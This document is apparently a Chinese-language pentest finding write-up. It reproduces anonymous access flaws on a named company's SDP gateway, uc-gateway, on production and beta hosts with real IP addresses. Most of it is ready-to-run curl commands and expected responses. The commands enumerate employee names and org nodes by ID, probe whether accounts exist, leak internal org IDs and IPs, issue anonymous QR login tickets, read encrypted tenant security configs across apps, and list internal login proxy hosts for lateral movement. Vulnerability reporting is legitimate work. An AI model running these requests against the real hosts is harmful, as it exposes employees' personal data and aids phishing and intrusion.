# SDP 零信任网关 uc-gateway 匿名数据面复现（生产双 Host + 预发布 beta 实例）

## 前置条件
1) 出口 IP 被 SDP 数据面准入（实测 VPS 134.122.169.32 可；本机 14.103.209.x 直连 GET 挂起）。
2) 目标 Host（三条：
   - 生产 `http://14.103.209.210` + `Host: uc-gateway.sdp.cn.ndhy.com`（80）
   - 生产 `https://14.103.209.210` + `Host: uc-gateway.cn.ndhy.com`（443，需 `-k`）
   - 预发布 `https://uc-gateway.beta.101.com` → `--resolve uc-gateway.beta.101.com:443:101.37.42.196`（Kong 3.11 EE，上游内网 10.136.10.125）
   必须 `curl --noproxy '*'` 直连；443 用 `--resolve` 固定 IP 并保住 SNI。
3) 无 Cookie/Token；仅需请求头 `sdp-app-id` 非空（实测任意非空值均可。前端真实值形如
   `b4fb92a0-af7f-49cb-b270-8f62afac1133` / `a33ada46-c6f0-4c9f-9a11-076e29c489c8`，是前端公开常量，不是凭据）。

## 0. Host 路由判定（先于一切接口测试）
```bash
curl -k --noproxy '*' -sS -D- --resolve uc-gateway.cn.ndhy.com:443:14.103.209.210 \
  https://uc-gateway.cn.ndhy.com/
```
期望 404（说明该 Host 已被 Kong 路由到上游，而非没有路由）：
```http
HTTP/2 404
content-length: 210

{"host_id":"uc-gateway.cn.ndhy.com","request_id":"uc-gateway-<内网IP>^<纳秒>^<id>","code":"WAF/URI_NOT_FOUND","message":"No handler found for GET /"}
```
判别口径：
- `404 + WAF/URI_NOT_FOUND + host_id` = 路由存在，可继续测接口。
- `404 + 约 103B + "no Route matched"` = 该 Host 未在 Kong 配置，换 Host 再试。
- 同一 IP 上对 uc-sso / uc-auth / uc-authentication / uc-component / uc-h5 / uc-user / uc-org /
  uc-api / uc-portal / ucm 等兄弟 Host 做阴性对照，全部回 103B "no Route matched"，
  才能证明命中的是独立配置的路由，而不是网关整体放行。

## 1. 员工对象读取
```bash
curl -k --noproxy '*' -sS -D- \
  --resolve uc-gateway.cn.ndhy.com:443:14.103.209.210 \
  -H 'sdp-app-id: <任意非空>' \
  'https://uc-gateway.cn.ndhy.com/v1.1/public/users/5'
```
期望：
```http
HTTP/2 200
content-type: application/json

{"user_id":5,"nick_name":"<中文姓名>","nick_name_py":"<拼音首字母>","nick_name_pinyin":"<全拼>","avatar_data":"<uuid>","node_items":[{"node_id":<数字>,"node_name":"<组织名>","node_type":"ORG","create_time":"<ISO8601>"}]}
```
返回真实姓名/拼音/头像 UUID/组织节点与创建时间，按数字 ID 递增即可批量枚举员工目录。

## 2. 用户 ID 存在性 oracle
```bash
curl --noproxy '*' -sS \
  -H 'Host: uc-gateway.sdp.cn.ndhy.com' -H 'sdp-app-id: x' \
  'http://14.103.209.210/v1.1/public/users/2'
```
期望：`400 Bad Request {"code":"UC/USER_NOT_FOUND","message":"成员未找到"}`
判据：200 = 用户存在；400 `UC/USER_NOT_FOUND` = 不存在。

## 3. 登录名存在性探测 + 内部 ID 泄露
```bash
curl --noproxy '*' -sS \
  -H 'Host: uc-gateway.sdp.cn.ndhy.com' -H 'sdp-app-id: x' \
  'http://14.103.209.210/v1.1/public/users?login_name=admin'
```
期望：
```http
HTTP/1.1 400 Bad Request
{"code":"UC/INST_ORGCODE_ORGIDENTITY_NOT_EXIST","message":"机构下不存在该组织节点，机构ID：[<数字>]，组织ID/组织代码/组织唯一码：[<数字>]"}
```
错误文案会把内部机构 ID / 组织 ID 一并回吐（beta 实例同样成立：机构ID 12 位、组织唯一码 12 位）。

## 4. 匿名签发扫码登录票据
```bash
curl --noproxy '*' -sS -D- -X POST \
  -H 'Host: uc-gateway.sdp.cn.ndhy.com' -H 'sdp-app-id: x' \
  -H 'Content-Length: 0' \
  'http://14.103.209.210/v1.1/qr_tickets'
```
期望：`200 OK {"ticket":"<uuid>","expire_at":<毫秒时间戳>}`
匿名可无限申请票据，构成扫码登录钓鱼/会话劫持的前置（票据本身不等于会话，别夸大）。

## 5. 匿名读取租户 security 配置密文
```bash
APP=b4fb92a0-af7f-49cb-b270-8f62afac1133
curl -k --noproxy '*' -sS -D- \
  --resolve uc-gateway.cn.ndhy.com:443:14.103.209.210 \
  -H "sdp-app-id: $APP" \
  "https://uc-gateway.cn.ndhy.com/v1.1/apps/$APP/security/uc-configs?type=web"
```
期望：`200`，约 7754B（beta 实例 9590B）：
```json
{"sdp_app_id":"<app-uuid>","security_config":"<base64 密文>"}
```
说明：
- header 的 `sdp-app-id` 与路径里的 `{sdp_app_id}` 取同值时最稳。
- **跨应用无归属校验（finding 650 新证据）**：换另外两个真实 app id 各自返回自己的密文；
  连不存在的 `00000000-0000-0000-0000-000000000000` 也返回 200 + 默认模板密文 ⇒ 未做 app 归属/存在性校验。
- `security_config` 是密文，不是明文配置。机理上密钥/IV 可由**同响应的 `Pinpoint-TraceID` 头**派生
  （finding#616）。beta 实例上按生产 `md5(traceid)` 派生解密失败，**不要拿"能读到密文"冒充"已解密配置"**。

## 6. 内部第三方登录代理主机清单（beta 实例独有）
```bash
curl -k --noproxy '*' -sS --resolve uc-gateway.beta.101.com:443:101.37.42.196 \
  -H 'sdp-app-id: <任意非空>' 'https://uc-gateway.beta.101.com/v1.1/third_plat_types'
```
期望：`200`，30122B，`items` 共 93 条，含 `*.beta.<内网域名>` 形式的第三方登录代理主机
（third-auth-proxy / login-ext / shop2 / wjt-mmrrt / vod-moe-login 等）。这些主机名是后续资产测绘与横向的候选清单。

## 7. 响应头信息泄露（次要）
`Pinpoint-TraceID` / `request_id` 形如 `uc-gateway-10.135.1.125^<纳秒>^<id>`，
直接暴露内网实例名与实例 IP（beta 实例回 `10.136.10.125`），可用于内网拓扑画像。

## 8. 阴性对照（必做，用于定性为"显式匿名面"）
```bash
# 随机路径不是通配放行
curl -k --noproxy '*' -sS --resolve uc-gateway.beta.101.com:443:101.37.42.196 \
  -H 'sdp-app-id: x' https://uc-gateway.beta.101.com/zzq31746rand1
# 期望 404 {"host_id":"...","code":"WAF/URI_NOT_FOUND","message":"No handler found for GET /zzq31746rand1"}

# 非 public 前缀仍要授权（beta 回 403 ACCOUNTTYPE_FORBIDDEN；生产回 400 AUTH_INVALID_AUTHORIZATION）
curl -k --noproxy '*' -sS --resolve uc-gateway.beta.101.com:443:101.37.42.196 \
  -H 'sdp-app-id: x' https://uc-gateway.beta.101.com/v1.1/users/1
# 期望 403 {"code":"UC/PERMISSION_ACCOUNTTYPE_FORBIDDEN"}
```

## 判据与边界
- 成立：0 返回带 host_id 的 WAF/URI_NOT_FOUND；1 返回真实员工对象；2 呈现 200/400 分叉；
  3 回吐机构/组织 ID；4 返回 ticket；5 返回 200 + 非空 security_config；6 返回 93 条内部主机。
- 证伪：不带 `sdp-app-id`（或置空）时 1/5 不再返回 200 与员工对象/security_config；
  或返回的是静态占位/脱敏值 —— 则本条不成立。
- 失败常见原因：
  - 0 字节 / 挂起：出口 IP 未被准入，或流量走了 CONNECT 代理（必须 `--noproxy '*'`）。
  - 443 TLS 报错：缺 `-k`，或只改了 Host 头没做 `--resolve`（SNI 不匹配会落到默认站点）。
  - 103B "no Route matched"：该 Host 未配置，换已知 Host，不要判成全网放行。
  - 401/403：`sdp-app-id` 为空；若任意值被拒，使用前端真实值并核对 vhost。
  - 502/503：Host/端口错误，或 Kong 上游不可用。
- 影响边界：未认证读取员工目录、账号存在性探测、匿名票据签发、跨应用租户安全配置**密文**读取、
  内部第三方登录代理主机清单与内网实例 IP 泄露；**未取得 token、会话或任何写权限**，未修改数据。